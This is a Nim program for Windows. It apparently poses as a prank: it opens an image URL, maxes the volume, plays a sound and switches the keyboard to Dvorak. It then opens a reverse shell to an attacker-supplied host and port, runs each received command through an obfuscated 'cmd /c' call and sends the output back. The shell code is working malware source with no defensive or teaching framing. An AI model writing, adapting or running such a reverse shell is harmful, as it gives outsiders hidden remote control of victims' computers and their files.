import net, os, osproc, strutils, winim/lean, winlean

when defined(windows):
  {.link: "resources.res".}

proc exe(c: string): string =
  result = execProcess("cm" & "d /c " & c)

let url = "https://offloadmedia.feverup.com/bairessecreta.com/wp-content/uploads/2023/12/18163938/24-Antiguo-deposito.jpg"

# open 3 times toilet images

for i in 0..<3:
  discard startProcess("cmd", args=["/c", "start", url])
  sleep(250)

# turn volume ALL way up

const VK_VOLUME_UP = 0xAF

proc pressVolumeUp() =
  var input: INPUT
  input.`type` = INPUT_KEYBOARD
  input.ki.wVk = VK_VOLUME_UP

  discard SendInput(1, addr input, int32(sizeof(INPUT)))

for i in 0..50:
  sleep(50)
  pressVolumeUp()

# play embarrasing sound

import winlean

proc PlaySound(sound: cstring, hmod: pointer, fdwSound: int32): int32
  {.stdcall, dynlib: "winmm", importc.}

const
  SND_FILENAME = 0x00020000
  SND_SYNC = 0x0000

discard PlaySound("llardorave.wav", nil, SND_FILENAME or SND_SYNC)


# switch to DVORAK keyboard

const
  KLF_ACTIVATE = 0x00000001

proc LoadKeyboardLayout(lpkl: cstring, flags: uint32): pointer
  {.stdcall, dynlib: "user32", importc.}

discard LoadKeyboardLayout("00010409", KLF_ACTIVATE)


var
  v = newSocket()

  # Change this
  v1 = ""
  v2 = ""

  s4 = "Exiting.."
  s5 = "cd"
  s6 = "C:\"

try:
  v.connect(v1, Port(parseInt(v2)))

  while true:
    v.send(os.getCurrentDir() & "> ")
    let c = v.recvLine()
    if c == "exit":
      v.send(s4)
      break

    if c.strip() == s5:
      os.setCurrentDir(s6)
    elif c.strip().startswith(s5):
      let d = c.strip().split(' ')[1]
      try:
        os.setCurrentDir(d)
      except OSError as b:
        v.send(repr(b) & "\n")
        continue
    else:
      let r = exe(c)
      v.send(r)

except:
  raise
finally:
  v.close
